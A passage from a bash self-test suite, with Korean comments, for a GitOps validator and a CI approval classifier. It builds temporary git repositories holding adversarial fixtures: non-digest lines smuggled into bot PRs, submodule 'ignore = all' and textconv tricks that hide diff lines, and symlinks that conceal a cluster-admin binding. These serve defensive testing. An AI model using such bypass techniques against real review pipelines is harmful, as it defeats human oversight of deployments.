    run_case author-mergebase-no-renames "$MB_REPO" 1 "${MB_ENV[@]}" --env "VALIDATE_BASE_SHA=$MB_C0" --env "VALIDATE_HEAD_SHA=$MB_CR" \
      "+[FAIL] 6 AUTHOR-file — 봇 'jt-ci[bot]'의 변경 파일 'platform/vault/kustomization.yaml' 불허" \
      "+[FAIL] 6 AUTHOR-file — 봇 diff: 파일 추가·삭제·이름/모드 변경 불허 (deleted file mode 100644)" \
      '-이름 변경 불허' '-similarity index' '-rename from' '-[PASS] 6 AUTHOR'
    # CHANGED_FILES가 주어지면 파일 목록은 그 값을 쓰고 diff만 계산한다: 목록(허용 파일 하나)에 없는 platform/vault 변경이
    # 계산된 diff에서 FAIL하고, 파일 목록 쪽 FAIL(…의 변경 파일 … 불허)은 없다
    run_case author-mergebase-given-files "$MB_REPO" 1 "${MB_ENV[@]}" --env "CHANGED_FILES=$MB_FILE" \
      --env "VALIDATE_BASE_SHA=$MB_C2" --env "VALIDATE_HEAD_SHA=$MB_C1B" \
      "+[FAIL] 6 AUTHOR-file — 봇 diff: 파일 'platform/vault/kustomization.yaml' 불허" \
      "+[FAIL] 6 AUTHOR-line — 봇 diff: images[].digest 외 줄 변경 불허 → 'resources: [pr-evil.yaml]'" \
      "-의 변경 파일 'platform/vault/kustomization.yaml' 불허" '-입력이 없음' '-[PASS] 6 AUTHOR'
    # 발신자 판정은 SHA 경로에서도 같다: 사람이 연 PR(작성자 사람)에 봇이 push(발신자 봇) — head 이력의 금지 파일 변경(c1b)이
    # merge-base ↔ head 전체 diff에서 FAIL한다(main 쪽 줄은 섞이지 않는다)
    run_case author-only-sender-sha-head-forbidden "$MB_REPO" 1 --env "$OA" --env "$SND_PR_EV" --env "PR_AUTHOR=$SND_HUMAN" \
      --env 'PR_SENDER=jt-ci[bot]' --env "VALIDATE_BASE_SHA=$MB_C2" --env "VALIDATE_HEAD_SHA=$MB_C1B" "$SND_BOT_LOGIN" \
      "+[FAIL] 6 AUTHOR-file — ${SND_LBL}의 변경 파일 'platform/vault/kustomization.yaml' 불허" \
      "+[FAIL] 6 AUTHOR-line — 봇 diff: images[].digest 외 줄 변경 불허 → 'resources: [pr-evil.yaml]'" \
      "-→ 'resources: [evil.yaml]'" '+결과(작성자 검사만 실행): FAIL' '-[PASS] 6 AUTHOR'
    if any_selected author-mergebase-diff-fails; then
      if mb_break 2>>"$TMP/mergebase.log"; then
        run_case author-mergebase-diff-fails "$MB_BROKEN" 1 "${MB_ENV[@]}" --env "VALIDATE_BASE_SHA=$MB_C2" --env "VALIDATE_HEAD_SHA=$MB_C1" \
          "+[FAIL] 6 AUTHOR-input — 봇 작성자 'jt-ci[bot]' — diff 계산 실패(git diff merge-base " \
          '+== 요약(작성자 검사만 실행' '+결과(작성자 검사만 실행): FAIL' '-[PASS] 6 AUTHOR' '-변경 파일 목록 계산 실패'
      else
        fail_case author-mergebase-diff-fails "객체를 지운 사본을 만들 수 없음 — $(tr -d '\r' < "$TMP/mergebase.log" | tail -n 3 | tr '\n' ' ')"
      fi
    else
      skip_cases author-mergebase-diff-fails
    fi
  else
    mb_why=$(tr -d '\r' < "$TMP/mergebase.log" | tail -n 3 | tr '\n' ' ')
    for c in "${MB_CASES[@]}"; do fail_case "$c" "임시 git 저장소를 만들 수 없음 — $mb_why"; done
  fi
else
  skip_cases "${MB_CASES[@]}"
fi

# git 작업 트리가 아닌 --root + SHA 입력 → fail-closed. --root는 저장소 안이어야 하므로 tests/.tmp/nogit 을 쓰고,
# GIT_CEILING_DIRECTORIES로 git이 그 위(이 저장소)로 올라가 찾지 못하게 한다
mkdir -p "$TMP/nogit"
run_case author-mergebase-not-git "$TMP/nogit" 1 "${MB_ENV[@]}" --env "GIT_CEILING_DIRECTORIES=$TMP" \
  --env 'VALIDATE_BASE_SHA=HEAD' --env 'VALIDATE_HEAD_SHA=HEAD' \
  "+[FAIL] 6 AUTHOR-input — 봇 작성자 'jt-ci[bot]'인데 git 저장소가 아니라 diff를 계산할 수 없음" \
  '+결과(작성자 검사만 실행): FAIL' '-[PASS] 6 AUTHOR' '-커밋으로 풀리지 않음'

# --- 검사 6 · hunk 구간(계약 판정 규칙 ③) · 제자리 교체(규칙 ②) — 실제 git diff 모양으로 ------------------------------------------
# tests/.tmp/lines/ 의 L0: 두 images 항목(demo는 digest 있음, side는 없음) + 끝줄 '-- guard: keep' 인 파일과, 줄 끝 개행 없이 digest
# 줄로 끝나는 파일. L0에서 갈라진 커밋마다 변경 한 가지를 담고 BASE = L0 · HEAD = 그 커밋으로 돌린다.
#   ok        demo digest 값만 교체                         → PASS
#   noeol     개행 없는 마지막 digest 줄 교체('-' / '\' / '+' / '\')   → PASS
#   move      demo의 digest 줄을 지우고 side에 추가(고정이 side로 옮겨 간다) → 짝 없는 삭제 + 짝 없는 추가
#   delete    demo의 digest 줄 삭제만                       → 짝 없는 삭제
#   add       side 뒤에 '- digest:' 목록 항목 삽입           → 짝 없는 추가
#   reshape   demo의 '    digest:' 를 '  - digest:' 로 교체(쌍이지만 새 images 항목이 된다) → digest 값 밖이 바뀐 교체
#   plusplus  끝에 '++ anything: goes' 추가 → diff 줄 '+++ anything: goes'(파일 머리줄과 같은 모양)
#   minusminus 끝줄 '-- guard: keep' 삭제 → diff 줄 '--- guard: keep'
LN_REPO="$TMP/lines"
LN_FILE='apps/lines/overlays/dev/kustomization.yaml'
LN_NOEOL='apps/noeol/overlays/dev/kustomization.yaml'
LN_L0=''
declare -A LN=()
ln_git() { tg "$LN_REPO" "$@"; }
ln_file() { # <demo의 digest 줄 | ''> <side 뒤에 붙일 줄 | ''> <꼬리(개행 포함)>
  {
    printf 'resources:\n  - ../../base\nimages:\n  - name: ghcr.io/example/demo\n    newName: ghcr.io/example/demo\n'
    if [[ -n $1 ]]; then printf '%s\n' "$1"; fi
    printf '  - name: ghcr.io/example/side\n    newName: ghcr.io/example/side\n'
    if [[ -n $2 ]]; then printf '%s\n' "$2"; fi
    printf '%s' "$3"
  } > "$LN_REPO/$LN_FILE"
}
ln_noeol() { # <digest 문자 1개> — 마지막 줄(digest) 뒤에 개행이 없다
  printf 'images:\n  - name: ghcr.io/example/noeol\n    newName: ghcr.io/example/noeol\n    digest: sha256:%s' "$(hex64 "$1")" > "$LN_REPO/$LN_NOEOL"
}
ln_variant() { # <이름> <명령>... — L0에서 갈라 명령으로 파일을 고치고 커밋한다 → LN[<이름>]
  local name=$1; shift
  ln_git checkout -q --detach "$LN_L0" || return 1
  "$@" || return 1
  ln_git commit -q -am "$name" || return 1
  LN[$name]=$(ln_git rev-parse HEAD) || return 1
}
ln_build() { # if 조건 안에서 부르므로 set -e가 꺼진다 — 단계마다 실패를 확인한다
  local g=$'-- guard: keep\n' dc="    digest: sha256:$(hex64 c)"
  mkdir -p "$LN_REPO/${LN_FILE%/*}" "$LN_REPO/${LN_NOEOL%/*}" || return 1
  ln_git init -q || return 1
  ln_file "$dc" '' "$g" || return 1
  ln_noeol a || return 1
  ln_git add -A || return 1
  ln_git commit -q -m l0 || return 1
  LN_L0=$(ln_git rev-parse HEAD) || return 1
  ln_variant ok ln_file "    digest: sha256:$(hex64 d)" '' "$g" || return 1
  ln_variant noeol ln_noeol d || return 1
  ln_variant move ln_file '' "$dc" "$g" || return 1
  ln_variant delete ln_file '' '' "$g" || return 1
  ln_variant add ln_file "$dc" "  - digest: sha256:$(hex64 e)" "$g" || return 1
  ln_variant reshape ln_file "  - digest: sha256:$(hex64 f)" '' "$g" || return 1
  ln_variant plusplus ln_file "$dc" '' "$g"$'++ anything: goes\n' || return 1
  ln_variant minusminus ln_file "$dc" '' '' || return 1
}
ln_case() { # <케이스> <변형> <기대 exit> [단언...]
  local c=$1 v=$2 w=$3; shift 3
  run_case "$c" "$LN_REPO" "$w" "${MB_ENV[@]}" --env "VALIDATE_BASE_SHA=$LN_L0" --env "VALIDATE_HEAD_SHA=${LN[$v]:-}" "$@"
}
LN_CASES=(author-only-inplace-ok author-only-inplace-noeol-ok author-only-inplace-move author-only-inplace-delete
  author-only-inplace-add author-only-inplace-reshape author-only-hunk-plusplus author-only-hunk-minusminus)
if any_selected "${LN_CASES[@]}"; then
  mkdir -p "$TMP"
  if ln_build 2>"$TMP/lines.log"; then
    HC=$(hex64 c)
    LN_OK="+[PASS] 6 AUTHOR — 봇 'jt-ci[bot]' PR: 변경 파일 1개 모두 overlays/dev kustomization, 변경 줄 모두 images[].digest 값의 제자리 교체"
    ln_case author-only-inplace-ok ok 0 "$LN_OK" '+결과(작성자 검사만 실행): PASS' '-[FAIL]'
    ln_case author-only-inplace-noeol-ok noeol 0 "$LN_OK" '+결과(작성자 검사만 실행): PASS' '-[FAIL]'
    ln_case author-only-inplace-move move 1 \
      "+[FAIL] 6 AUTHOR-line — ${IP_DEL}'    digest: sha256:$HC'" "+[FAIL] 6 AUTHOR-line — ${IP_ADD}'    digest: sha256:$HC'" \
      '-images[].digest 외 줄' '-[PASS] 6 AUTHOR'
    ln_case author-only-inplace-delete delete 1 \
      "+[FAIL] 6 AUTHOR-line — ${IP_DEL}'    digest: sha256:$HC'" "-$IP_ADD" '-images[].digest 외 줄' '-[PASS] 6 AUTHOR'
    ln_case author-only-inplace-add add 1 \
      "+[FAIL] 6 AUTHOR-line — ${IP_ADD}'  - digest: sha256:$(hex64 e)'" "-$IP_DEL" '-images[].digest 외 줄' '-[PASS] 6 AUTHOR'
    ln_case author-only-inplace-reshape reshape 1 \
      "+[FAIL] 6 AUTHOR-line — 봇 diff: 제자리 교체만 허용 — digest 값 밖이 바뀐 교체 '    digest: sha256:$HC' → '  - digest: sha256:$(hex64 f)'" \
      "-$IP_DEL" "-$IP_ADD" '-images[].digest 외 줄' '-[PASS] 6 AUTHOR'
    ln_case author-only-hunk-plusplus plusplus 1 \
      "+[FAIL] 6 AUTHOR-line — 봇 diff: images[].digest 외 줄 변경 불허 → '++ anything: goes'" \
      "+[FAIL] 6 AUTHOR-line — ${IP_ADD}'++ anything: goes'" '-[PASS] 6 AUTHOR'
    ln_case author-only-hunk-minusminus minusminus 1 \
      "+[FAIL] 6 AUTHOR-line — 봇 diff: images[].digest 외 줄 변경 불허 → '-- guard: keep'" \
      "+[FAIL] 6 AUTHOR-line — ${IP_DEL}'-- guard: keep'" '-[PASS] 6 AUTHOR'
  else
    ln_why=$(tr -d '\r' < "$TMP/lines.log" | tail -n 3 | tr '\n' ' ')
    for c in "${LN_CASES[@]}"; do fail_case "$c" "임시 git 저장소를 만들 수 없음 — $ln_why"; done
  fi
else
  skip_cases "${LN_CASES[@]}"
fi

# --- 검사 6 · diff 옵션 고정(계약 판정 규칙 ④): 저장소 내용·설정이 출력 모양을 바꾸지 못한다 ------------------------------------------
#   submodule  base에 이미 'ignore = all' 인 .gitmodules + gitlink sub. head = digest 한 줄 + gitlink 변경. 옵션 없이는 git diff가
#              gitlink 변경을 통째로 숨긴다(파일 목록·diff 모두) → --ignore-submodules=none 이면 'sub'가 드러나 FAIL
#   textconv   .gitattributes '*.yaml diff=digestonly' + (러너 설정을 흉내 낸) diff.digestonly.textconv='grep digest'. head = namespace
#              변경 + digest 교체. textconv가 켜져 있으면 diff에 digest 줄만 남는다 → --no-textconv 이면 namespace 줄이 드러나 FAIL
FMT_SUB="$TMP/submodule"
FMT_TC="$TMP/textconv"
FMT_S0=''; FMT_S1=''; FMT_T0=''; FMT_T1=''
fmt_build() { # if 조건 안에서 부르므로 set -e가 꺼진다 — 단계마다 실패를 확인한다
  mkdir -p "$FMT_SUB/${MB_FILE%/*}" "$FMT_TC/${MB_FILE%/*}" || return 1
  tg "$FMT_SUB" init -q || return 1
  printf '[submodule "sub"]\n\tpath = sub\n\turl = ./sub\n\tignore = all\n' > "$FMT_SUB/.gitmodules" || return 1
  printf 'images:\n  - name: ghcr.io/example/demo\n    digest: sha256:%s\n' "$(hex64 a)" > "$FMT_SUB/$MB_FILE" || return 1
  tg "$FMT_SUB" add -A || return 1
  tg "$FMT_SUB" update-index --add --cacheinfo "160000,$(hex40 1),sub" || return 1
  tg "$FMT_SUB" commit -q -m s0 || return 1
  FMT_S0=$(tg "$FMT_SUB" rev-parse HEAD) || return 1
  printf 'images:\n  - name: ghcr.io/example/demo\n    digest: sha256:%s\n' "$(hex64 b)" > "$FMT_SUB/$MB_FILE" || return 1
  tg "$FMT_SUB" add "$MB_FILE" || return 1
  tg "$FMT_SUB" update-index --cacheinfo "160000,$(hex40 2),sub" || return 1
  tg "$FMT_SUB" commit -q -m s1 || return 1
  FMT_S1=$(tg "$FMT_SUB" rev-parse HEAD) || return 1
  tg "$FMT_TC" init -q || return 1
  printf '*.yaml diff=digestonly\n' > "$FMT_TC/.gitattributes" || return 1
  printf 'namespace: jt-dev\nimages:\n  - name: ghcr.io/example/demo\n    digest: sha256:%s\n' "$(hex64 a)" > "$FMT_TC/$MB_FILE" || return 1
  tg "$FMT_TC" add -A || return 1
  tg "$FMT_TC" commit -q -m t0 || return 1
  FMT_T0=$(tg "$FMT_TC" rev-parse HEAD) || return 1
  printf 'namespace: jt-prod\nimages:\n  - name: ghcr.io/example/demo\n    digest: sha256:%s\n' "$(hex64 b)" > "$FMT_TC/$MB_FILE" || return 1
  tg "$FMT_TC" commit -q -am t1 || return 1
  FMT_T1=$(tg "$FMT_TC" rev-parse HEAD) || return 1
}
FMT_CASES=(author-mergebase-submodule-ignore author-mergebase-no-textconv)
if any_selected "${FMT_CASES[@]}"; then
  mkdir -p "$TMP"
  if fmt_build 2>"$TMP/format.log"; then
    run_case author-mergebase-submodule-ignore "$FMT_SUB" 1 "${MB_ENV[@]}" --env "VALIDATE_BASE_SHA=$FMT_S0" --env "VALIDATE_HEAD_SHA=$FMT_S1" \
      "+[FAIL] 6 AUTHOR-file — 봇 'jt-ci[bot]'의 변경 파일 'sub' 불허" "+[FAIL] 6 AUTHOR-file — 봇 diff: 파일 'sub' 불허" \
      '+결과(작성자 검사만 실행): FAIL' '-[PASS] 6 AUTHOR'
    run_case author-mergebase-no-textconv "$FMT_TC" 1 "${MB_ENV[@]}" --env "VALIDATE_BASE_SHA=$FMT_T0" --env "VALIDATE_HEAD_SHA=$FMT_T1" \
      --env 'GIT_CONFIG_COUNT=1' --env 'GIT_CONFIG_KEY_0=diff.digestonly.textconv' --env 'GIT_CONFIG_VALUE_0=grep digest' \
      "+[FAIL] 6 AUTHOR-line — 봇 diff: images[].digest 외 줄 변경 불허 → 'namespace: jt-prod'" \
      '+결과(작성자 검사만 실행): FAIL' '-[PASS] 6 AUTHOR'
  else
    fmt_why=$(tr -d '\r' < "$TMP/format.log" | tail -n 3 | tr '\n' ' ')
    for c in "${FMT_CASES[@]}"; do fail_case "$c" "임시 git 저장소를 만들 수 없음 — $fmt_why"; done
  fi
else
  skip_cases "${FMT_CASES[@]}"
fi

# --- 검사 11.5 · 심볼릭 링크(계약 형식별 정책 「심볼릭 링크」 행 — --root 트리 어디든) — 임시 트리 · 임시 git 저장소(tests/.tmp) ---------------
# 링크는 커밋되는 픽스처로 두지 않는다(fmt-dirsource-link와 같은 이유 · 같은 만드는 법). 원본 fixtures/fmt/symlink/(링크의 대상만 — 파일 열거 밖인
# tests/ 아래)를 tests/.tmp/fmt-symlink/로 복사하고 링크 셋을 만든다:
#   ⓐ 파일 링크      platform/vault/kustomization.yaml → ../../tests/payload/kustomization.yaml — kustomization 열거(find -type f)가 세지 않는다
#   ⓑ 디렉터리 링크  platform/cloudflared → ../tests/hidden-cf — 컴포넌트 디렉터리 자체가 링크(2026-09-30 수정 빌더의 재현 모양: 안의 cluster-admin
#                    바인딩이 모든 검사의 시야 밖에서 렌더되어 exit 0이었다)
#   ⓒ 깨진 링크      platform/broken.yaml → ../tests/payload/missing.yaml
# 이 트리에는 Application이 없어 directory source 경로가 없다 — 링크를 거는 것은 11.5뿐이다(11.3 FAIL 없음).
#   fmt-symlink        --root가 git 작업 트리 안(tests/.tmp는 무시 대상이라 인덱스 항목 0) — ①(작업 트리)이 셋을 건다
#   fmt-symlink-nogit  같은 트리를 GIT_CEILING_DIRECTORIES로 git 밖에 둔다 — ②(인덱스)를 볼 수 없다는 사실을 적고도 ①이 돈다(fail-open 아님)
#   fmt-symlink-index  임시 git 저장소: 작업 트리의 platform/cloudflared는 일반 파일(링크 대상 문자열 — core.symlinks=false 체크아웃의 모양)이고
#                      인덱스에만 모드 120000(update-index --cacheinfo) — ①은 못 보고 ②가 건다. 링크를 만들지 않으므로 어느 환경에서나 돈다
# 링크를 만들 수 없는 환경에서는 앞 두 케이스가 이유를 적은 [SKIP]이다(fmt-dirsource-link와 같다 — CI · 판정용 실행에서는 실패).
SL_ROOT="$TMP/fmt-symlink"
SL_IDX="$TMP/fmt-symlink-index"
SL_WHY=''
sl_tree() { # → 0 준비됨 · 1 준비 실패 · 2 링크를 만들 수 없는 환경(SL_WHY에 이유)
  local l
  mkdir -p "$SL_ROOT/platform/vault" || return 1
  cp -R "$FIX/fmt/symlink/." "$SL_ROOT/" || return 1
  if ! ( cd "$SL_ROOT/platform" && export MSYS="${MSYS:+$MSYS }winsymlinks:nativestrict" \
         && ln -s ../../tests/payload/kustomization.yaml vault/kustomization.yaml && ln -s ../tests/hidden-cf cloudflared \
         && ln -s ../tests/payload/missing.yaml broken.yaml ); then
    SL_WHY='ln -s 실패(Windows는 개발자 모드나 관리자 권한이 있어야 진짜 링크를 만든다)'; return 2
  fi
  for l in vault/kustomization.yaml cloudflared broken.yaml; do
    [[ -L "$SL_ROOT/platform/$l" ]] || { SL_WHY="ln -s가 링크가 아닌 것을 만들었다(platform/$l)"; return 2; }
  done
}
sl_index_tree() { # 임시 git 저장소 — 작업 트리에는 일반 파일 · 인덱스에는 모드 120000(if 조건 안에서 부르므로 set -e가 꺼진다 — 단계마다 확인한다)
  local blob
  mkdir -p "$SL_IDX/platform" || return 1
  tg "$SL_IDX" init -q || return 1
  cp -R "$FIX/fmt/symlink/tests" "$SL_IDX/" || return 1
  printf '%s' '../tests/hidden-cf' > "$SL_IDX/platform/cloudflared" || return 1
  tg "$SL_IDX" add -A -- tests || return 1
  blob=$(printf '%s' '../tests/hidden-cf' | tg "$SL_IDX" hash-object -w --stdin) || return 1
  tg "$SL_IDX" update-index --add --cacheinfo "120000,$blob,platform/cloudflared" || return 1
  [[ -f "$SL_IDX/platform/cloudflared" && ! -L "$SL_IDX/platform/cloudflared" ]]
}
SL='[FAIL] 11.5 FMT-symlink — '
SL_NOIDX='11.5 git 인덱스를 보지 않았다'
# ②가 도는 것(인덱스를 읽음)의 음성 단언은 이 저장소가 git 작업 트리일 때만 건다(CI · 로컬 체크아웃 — git 밖에서 돌린 자기검사는 그 줄이 정답이다)
sl_inrepo=()
if [[ $(git -C "$HERE" rev-parse --is-inside-work-tree 2>/dev/null) == true ]]; then sl_inrepo=("-$SL_NOIDX"); fi
SL_CASES=(fmt-symlink fmt-symlink-nogit)
if any_selected "${SL_CASES[@]}"; then
  mkdir -p "$TMP"
  sl_rc=0; sl_tree 2>>"$TMP/fmt-symlink.log" || sl_rc=$?
  if [[ $sl_rc == 0 ]]; then
    run_case fmt-symlink "$SL_ROOT" 1 \
      "+${SL}platform/vault/kustomization.yaml: 심볼릭 링크 금지(→ '../../tests/payload/kustomization.yaml')" \
      "+${SL}platform/cloudflared: 심볼릭 링크 금지(→ '../tests/hidden-cf')" \
      "+${SL}platform/broken.yaml: 심볼릭 링크 금지(→ '../tests/payload/missing.yaml' · 대상 없음)" \
      '-[PASS] 11.5 FMT-symlink' '-[FAIL] 11.3' '-git 인덱스의 모드 120000' "${sl_inrepo[@]}"
    run_case fmt-symlink-nogit "$SL_ROOT" 1 --env "GIT_CEILING_DIRECTORIES=$TMP" \
      "+$SL_NOIDX(git 작업 트리가 아니다)" \
      "+${SL}platform/cloudflared: 심볼릭 링크 금지(→ '../tests/hidden-cf')" \
      '-[PASS] 11.5 FMT-symlink'
  elif [[ $sl_rc == 2 && ${VALIDATE_TESTS_REQUIRE_TOOLS:-0} != 1 && ${CI:-} != true ]]; then
    for c in "${SL_CASES[@]}"; do
      selected "$c" || continue
      NSKIP=$((NSKIP + 1))
      printf '[SKIP] %s — 이 환경에서 심볼릭 링크를 만들 수 없다: %s — 11.5의 작업 트리 판정(①)은 이번 실행에서 확인되지 않았다(CI 러너는 돌린다)\n' "$c" "$SL_WHY"
    done
  else
    sl_why=${SL_WHY:-$(tr -d '\r' < "$TMP/fmt-symlink.log" | tail -n 3 | tr '\n' ' ')}
    for c in "${SL_CASES[@]}"; do fail_case "$c" "임시 트리를 만들 수 없음 — $sl_why"; done
  fi
else
  skip_cases "${SL_CASES[@]}"
fi
if any_selected fmt-symlink-index; then
  mkdir -p "$TMP"
  if sl_index_tree 2>"$TMP/fmt-symlink-index.log"; then
    run_case fmt-symlink-index "$SL_IDX" 1 \
      "+${SL}platform/cloudflared: git 인덱스의 모드 120000(심볼릭 링크) 금지" \
      "-${SL}platform/cloudflared: 심볼릭 링크 금지" '-[PASS] 11.5 FMT-symlink' "-$SL_NOIDX"
  else
    fail_case fmt-symlink-index "임시 git 저장소를 만들 수 없음 — $(tr -d '\r' < "$TMP/fmt-symlink-index.log" | tail -n 3 | tr '\n' ' ')"
  fi
else
  skip_cases fmt-symlink-index
fi

# --- 승인 관문 classify(T075 D23 · 계약 §validate.yml 8 ① — 사용자 결정 UD-14와 그 보완) — 임시 git 저장소(tests/.tmp) ----------------------
# .github/workflows/validate.yml의 job classify 스텝 "classify"의 인라인 스크립트(run:)를 yq로 꺼내 임시 저장소에서 그대로 돌린다(사본을 고치지 않는다 —
# 워크플로가 실제로 실행하는 글자를 본다). 저장소: c0(README.md) — refs/remotes/origin/main = c0. 케이스마다 c0 위에 경로 하나를 더한 커밋을
# 임시 인덱스로 만들어(작업 트리를 건드리지 않는다) HEAD_SHA로 넘기고, GITHUB_OUTPUT의 approval 값을 단언한다.
#   need = 경로 성분 단위로 apps/<pod>/overlays/prod · apps/<pod>/base(자체와 그 아래) · clusters/oci-k3s/apps/<이름>-prod.yaml(.yml 포함) ·
#          clusters/oci-k3s/projects · bootstrap/argocd(자체와 그 아래) 중 하나. 판정 실패(HEAD가 체크아웃에 없음 등)도 need(fail-closed)
#   skip = 그 밖(dev overlay · <pod>-dev.yaml · platform-*.yaml · platform/** · tests/** · .github/** · 문서 · 성분이 다른 이름 projects-x · argocd-x · prod-x)
CL_WF="$HERE/../.github/workflows/validate.yml"
CL_REPO="$TMP/classify"
CL_SCRIPT="$TMP/classify-run.sh"
CL_C0=''; CL_HEAD=''; CL_OUT=''
cl_build() { # if 조건 안에서 부르므로 set -e가 꺼진다 — 단계마다 실패를 확인한다
  mkdir -p "$CL_REPO" || return 1
  tg "$CL_REPO" init -q || return 1
  printf 'base\n' > "$CL_REPO/README.md" || return 1
  tg "$CL_REPO" add -A || return 1
  tg "$CL_REPO" commit -q -m c0 || return 1
  CL_C0=$(tg "$CL_REPO" rev-parse HEAD) || return 1
  tg "$CL_REPO" update-ref refs/remotes/origin/main "$CL_C0" || return 1
  yq '.jobs.classify.steps[] | select(.id == "classify") | .run' "$CL_WF" > "$CL_SCRIPT" || return 1
  [[ -s $CL_SCRIPT ]]
}
cl_commit() { # <경로> → 전역 CL_HEAD: c0 위에 그 경로(내용 'x')를 더한 커밋 — 임시 인덱스(작업 트리 · HEAD를 건드리지 않는다)
  local blob tree idx="$TMP/classify.index"
  rm -f "$idx"
  blob=$(printf 'x\n' | tg "$CL_REPO" hash-object -w --stdin) || return 1
  GIT_INDEX_FILE=$idx tg "$CL_REPO" read-tree "$CL_C0" || return 1
  GIT_INDEX_FILE=$idx tg "$CL_REPO" update-index --add --cacheinfo "100644,$blob,$1" || return 1
  tree=$(GIT_INDEX_FILE=$idx tg "$CL_REPO" write-tree) || return 1
  CL_HEAD=$(printf 'c\n' | tg "$CL_REPO" commit-tree "$tree" -p "$CL_C0") || return 1
}
cl_run() { # <HEAD_SHA> → 전역 CL_OUT(approval 값 — 출력이 없으면 빈 값). 스크립트의 종료 코드는 보지 않는다(판정은 출력 값이다)
  local out="$TMP/classify.output" sum="$TMP/classify.summary"
  : > "$out" && : > "$sum" || return 1
  ( cd "$CL_REPO" && HEAD_SHA=$1 GITHUB_OUTPUT=$out GITHUB_STEP_SUMMARY=$sum RUNNER_TEMP=$TMP bash "$CL_SCRIPT" ) > /dev/null 2>&1 || true
  CL_OUT=$(sed -n 's/^approval=//p' "$out" | tr -d '\r')
}
cl_case() { # <케이스> <기대 approval(need|skip)> <경로 | --bad-head> — 필터 밖이면 건너뜀으로 센다
  local name=$1 want=$2 path=$3 head
  selected "$name" || return 0
  if [[ $path == --bad-head ]]; then
    head=$(hex40 f)   # 형식은 맞지만 체크아웃에 없는 커밋 — 판정 실패 → need(fail-closed)
  elif ! cl_commit "$path" 2>>"$TMP/classify.log"; then
    N=$((N + 1)); NF=$((NF + 1)); FAILED+=("$name")
    printf '[FAIL] %s\n       - 준비 실패: 커밋을 만들 수 없음(%s) — %s\n' "$name" "$path" "$(tr -d '\r' < "$TMP/classify.log" | tail -n 2 | tr '\n' ' ')"
    return 0
  else
    head=$CL_HEAD
  fi
  cl_run "$head"
  N=$((N + 1))
  if [[ $CL_OUT == "$want" ]]; then
    printf '[PASS] %s\n' "$name"
  else
    NF=$((NF + 1)); FAILED+=("$name")
    printf '[FAIL] %s\n       - approval=%s ≠ 기대 %s(경로 %s)\n' "$name" "${CL_OUT:-(출력 없음)}" "$want" "$path"
  fi
}
CL_CASES=(classify-need-prod-overlay classify-need-prod-overlay-deep classify-need-base classify-need-base-deep classify-need-prod-app
  classify-need-prod-app-yml classify-need-projects-dev classify-need-projects-kustomization classify-need-bootstrap-argocd classify-need-bad-head
  classify-skip-dev-overlay classify-skip-dev-app classify-skip-platform-app classify-skip-platform classify-skip-tests classify-skip-github
  classify-skip-docs classify-skip-projects-x classify-skip-argocd-x classify-skip-prod-x classify-skip-base-x
  classify-need-apps-kustomization-cap classify-need-apps-kustomization classify-need-apps-txt classify-need-apps-json classify-need-apps-subdir
  classify-skip-apps-platform classify-skip-apps-dev classify-skip-apps-readme)
if any_selected "${CL_CASES[@]}"; then
  mkdir -p "$TMP"
  if cl_build 2>"$TMP/classify.log"; then
    cl_case classify-need-prod-overlay need apps/identity-admin/overlays/prod/kustomization.yaml
    cl_case classify-need-prod-overlay-deep need apps/identity-admin/overlays/prod/sub/deep/x.yaml
    cl_case classify-need-base need apps/identity-admin/base/configmap.yaml
    cl_case classify-need-base-deep need apps/identity-admin/base/sub/x.yaml
    cl_case classify-need-prod-app need clusters/oci-k3s/apps/identity-admin-prod.yaml
    cl_case classify-need-prod-app-yml need clusters/oci-k3s/apps/blog-prod.yml
    cl_case classify-need-projects-dev need clusters/oci-k3s/projects/dev.yaml
    cl_case classify-need-projects-kustomization need clusters/oci-k3s/projects/kustomization.yaml
    cl_case classify-need-bootstrap-argocd need bootstrap/argocd/argocd-cm.yaml
    cl_case classify-need-bad-head need --bad-head
    cl_case classify-skip-dev-overlay skip apps/identity-admin/overlays/dev/kustomization.yaml
    cl_case classify-skip-dev-app skip clusters/oci-k3s/apps/identity-admin-dev.yaml
    cl_case classify-skip-platform-app skip clusters/oci-k3s/apps/platform-vault.yaml
    cl_case classify-skip-platform skip platform/vault/kustomization.yaml
    cl_case classify-skip-tests skip tests/validate.sh
    cl_case classify-skip-github skip .github/workflows/validate.yml
    cl_case classify-skip-docs skip README.md
    cl_case classify-skip-projects-x skip clusters/oci-k3s/projects-x/dev.yaml
    cl_case classify-skip-argocd-x skip bootstrap/argocd-x/kustomization.yaml
    cl_case classify-skip-prod-x skip apps/identity-admin/overlays/prod-x/kustomization.yaml
    cl_case classify-skip-base-x skip apps/identity-admin/base-x/kustomization.yaml
    # (T075 보정 2026-11-18 — GP-1 리뷰 G1B-2 · 계약 §validate.yml 8 ① 보완) clusters/oci-k3s/apps 아래에서 바로 아래의 *.yaml · *.yml도 README.md도
    #   아닌 경로 = need(validate 11.6과 같은 집합 — kustomization 파일은 대소문자 무관 · *.yaml 이름이어도 need)
    cl_case classify-need-apps-kustomization-cap need clusters/oci-k3s/apps/Kustomization
    cl_case classify-need-apps-kustomization need clusters/oci-k3s/apps/kustomization.yaml
    cl_case classify-need-apps-txt need clusters/oci-k3s/apps/evil.txt
    cl_case classify-need-apps-json need clusters/oci-k3s/apps/x.json
    cl_case classify-need-apps-subdir need clusters/oci-k3s/apps/sub/a.yaml
    cl_case classify-skip-apps-platform skip clusters/oci-k3s/apps/platform-foo.yaml
    cl_case classify-skip-apps-dev skip clusters/oci-k3s/apps/x-dev.yaml
    cl_case classify-skip-apps-readme skip clusters/oci-k3s/apps/README.md
  else
    cl_why=$(tr -d '\r' < "$TMP/classify.log" | tail -n 3 | tr '\n' ' ')
    for c in "${CL_CASES[@]}"; do fail_case "$c" "임시 git 저장소를 만들 수 없음 — $cl_why"; done
  fi
else
  skip_cases "${CL_CASES[@]}"
fi

# --- 저장소 밖 root 거부(exit 2) — 실제 트리 검사는 여기서 하지 않는다(트리 상태에 따라 결과가 달라지므로) -----
if selected root-outside-repo-rejected; then
  outside_rc=0
  bash "$VALIDATE" --root / >/dev/null 2>&1 || outside_rc=$?
  N=$((N + 1))
  if [[ $outside_rc == 2 ]]; then printf '[PASS] root-outside-repo-rejected\n'; else NF=$((NF + 1)); FAILED+=(root-outside-repo-rejected); printf '[FAIL] root-outside-repo-rejected (exit %s ≠ 2)\n' "$outside_rc"; fi
fi

if [[ -n $ONLY ]]; then
  printf "\n== 자기검사 요약(부분 실행 — 필터 '%s' · 건너뜀 %d): %d 케이스, 실패 %d ==\n" "$ONLY" "$NSKIP" "$N" "$NF"
  if [[ $N -eq 0 ]]; then
